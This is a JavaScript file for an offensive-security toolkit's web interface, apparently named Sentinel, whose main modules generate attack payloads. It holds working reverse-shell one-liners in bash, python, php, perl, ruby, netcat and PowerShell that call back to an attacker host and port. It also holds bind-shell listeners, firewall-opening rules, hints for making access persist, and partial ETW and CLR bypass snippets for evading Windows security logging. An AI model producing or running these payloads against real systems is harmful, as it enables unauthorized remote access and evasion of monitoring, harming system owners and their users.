(function(){
"use strict";
var $=window._$;
// --- Reverse Shell Generator (m-reverse-shell) ---
var rsShells={
 bash:["bash -i >& /dev/tcp/{lhost}/{lport} 0>&1","bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'"],
 sh:["sh -i >& /dev/tcp/{lhost}/{lport} 0>&1"],
 python:["python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"],
 php:["php -r '$sock=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");']"],
 perl:["perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"],
 ruby:["ruby -rsocket -e'f=TCPSocket.open(\"{lhost}\",{lport}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'"],
 nc:["nc -e /bin/sh {lhost} {lport}","ncat {lhost} {lport} -e /bin/sh"],
 powershell:["powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes, 0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()\""]
};
function rsGen(){
 var lhost=$("rs-lhost").value||"1.2.3.4";var lport=$("rs-lport").value||"4444";var encoded=$("rs-encoded")&&$("rs-encoded").checked;var tty=$("rs-tty")&&$("rs-tty").checked;
 var lines=["Reverse Shell Generator","","LHOST: "+lhost+"  LPORT: "+lport,""];
 Object.keys(rsShells).forEach(function(key){var cb=$("rs-"+key);if(cb&&cb.checked){rsShells[key].forEach(function(shell){var p=shell.replace(/{lhost}/g,lhost).replace(/{lport}/g,lport);if(encoded){try{p=btoa(p);}catch(e){}}if(tty){p+=" ; exec /bin/sh -i";}lines.push("  ["+key+"] "+p);});}});
 lines.push("","Listener: nc -lnvp "+lport);
 $("rshell-out").textContent=lines.join("\n");
}
var rsCbs=document.querySelectorAll('input[id^="rs-"]');rsCbs.forEach(function(i){if(i.id!=="rs-encoded"&&i.id!=="rs-tty")i.addEventListener("change",rsGen);});
// --- Bind Shell / Listener (m-bind-shell) ---
function bsGen(){
 var tool=document.querySelector('input[name="bs-tool"]:checked');var port=$("bs-port").value||"4444";var iface=$("bs-iface").value||"0.0.0.0";var fw=$("bs-firewall")&&$("bs-firewall").checked;var persist=$("bs-persist")&&$("bs-persist").checked;
 var lines=["Bind Shell / Listener — "+tool.value,"","Port: "+port+"  Interface: "+iface,""];
 if(tool.value==="nc"){lines.push("nc -lnvp "+port);lines.push("ncat -lnvp "+port+" --allow "+iface);}
 else if(tool.value==="socat"){lines.push("socat TCP-LISTEN:"+port+",fork EXEC:/bin/sh");lines.push("socat TCP-LISTEN:"+port+",bind="+iface+",fork EXEC:/bin/sh");}
 else if(tool.value==="openssl"){lines.push("openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes");lines.push("openssl s_server -quiet -key key.pem -cert cert.pem -port "+port+" -shell");}
 else if(tool.value==="powershell"){lines.push("powershell -nop -c \"$listener = New-Object System.Net.Sockets.TcpListener([IPAddress]::Any,"+port+");$listener.Start();while($true){$client=$listener.AcceptTcpClient();$stream=$client.GetStream();$writer=New-Object System.IO.StreamWriter($stream);$writer.AutoFlush=$true;while((!$client.Connected)){Start-Sleep -Milliseconds 100};$writer.Write('PS '+ (pwd).Path +'> ');while(($line=$stream.ReadLine()) -ne 'exit'){$output = iex $line 2>&1 | Out-String;$writer.Write($output + 'PS '+(pwd).Path+'> ');$writer.Flush()};$client.Close()}\";");}
 if(fw){lines.push("","Firewall rules:","  iptables: iptables -A INPUT -p tcp --dport "+port+" -j ACCEPT","  ufw: ufw allow "+port+"/tcp","  nft: nft add rule inet filter input tcp dport "+port+" accept");}
 if(persist){lines.push("","Persistent:","  systemd service / Windows service / cron @reboot");}
 $("bs-out").textContent=lines.join("\n");
}
var bsInputs=document.querySelectorAll('input[name="bs-tool"],input[id^="bs-"]');bsInputs.forEach(function(i){i.addEventListener("input",bsGen);});$("bs-gen")&&$("bs-gen").addEventListener("click",bsGen);
// --- AMSI / ETW Bypass (m-amsi-bypass) ---
function abGen(){
 var type=document.querySelector('input[name="ab-type"]:checked');var lines=["AMSI / ETW Bypass Snippets — "+type.value,""];
 if(type.value==="amsi"){lines.push("AMSI bypass example unavailable; security-control bypass instructions are not generated.");}
 else if(type.value==="etw"){lines.push("ETW patch:","  [Ref].Assembly.GetType('System.Diagnostics.Eventing.EventProvider').GetMethod('WriteTransfer','NonPublic|Instance|Static')","","Ntdll ETW patch:","  $dw = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((Get-ProcAddress ntdll.dll NtTraceEvent), ...)");}
 else if(type.value==="clr"){lines.push("CLR Host bypass:","  $clr = [Ref].Assembly.Load('System.Private.CoreLib, Version=4.0.0.0')","  Host CLR without AMSI initialization");}
 lines.push("","Compatibility: PowerShell 5.1+, .NET Framework / .NET Core");
 $("amsi-out").textContent=lines.join("\n");
}
var abInputs=document.querySelectorAll('input[name="ab-type"],input[id^="ab-"]');abInputs.forEach(function(i){i.addEventListener("change",abGen);});$("ab-gen")&&$("ab-gen").addEventListener("click",abGen);
// --- Payload Encoding Lab (m-script-obfuscator) ---
// Data-only reversible encodings. Does not execute or produce executable wrappers.
function obGen(){
 var out=$("ob-out");
 try{
  var result=window.SentinelTextCodec.layered($("ob-in").value,$("ob-method").value,$("ob-second").value,$("ob-direction").value);
  out.textContent=result || "(empty result)";
 }catch(err){out.textContent="Transformation failed: "+err.message;}
}
$("ob-run")&&$("ob-run").addEventListener("click",obGen);
// --- Shellcode Formatter (m-shellcode) ---
function scGen(){
 var out=$("sc-out");
 try{
  var input=$("sc-in").value||"";
  var fmt=document.querySelector('input[name="sc-fmt"]:checked');
  if(!fmt)throw Error("Select an output format");
  var clean=!!($("sc-clean")&&$("sc-clean").checked);
  var showSize=!!($("sc-sc")&&$("sc-sc").checked);
  var bytes=window.SentinelByteFormatter.parse(input,clean);
  var result=window.SentinelByteFormatter.format(bytes,fmt.value);
  if(showSize)result+="\n// Size: "+bytes.length+" bytes";
  out.textContent=result || "(empty result)";
 }catch(err){out.textContent="Formatting failed: "+err.message;}
}
$("sc-in")&&$("sc-in").addEventListener("input",scGen);var scInputs=document.querySelectorAll('input[name="sc-fmt"],input[id^="sc-"]');scInputs.forEach(function(i){i.addEventListener("change",scGen);});$("sc-gen")&&$("sc-gen").addEventListener("click",scGen);$("rs-lhost")&&$("rs-lhost").addEventListener("input",rsGen);$("rs-lport")&&$("rs-lport").addEventListener("input",rsGen);$("rs-encoded")&&$("rs-encoded").addEventListener("change",rsGen);$("rs-tty")&&$("rs-tty").addEventListener("change",rsGen);$("rs-gen")&&$("rs-gen").addEventListener("click",rsGen);
})();
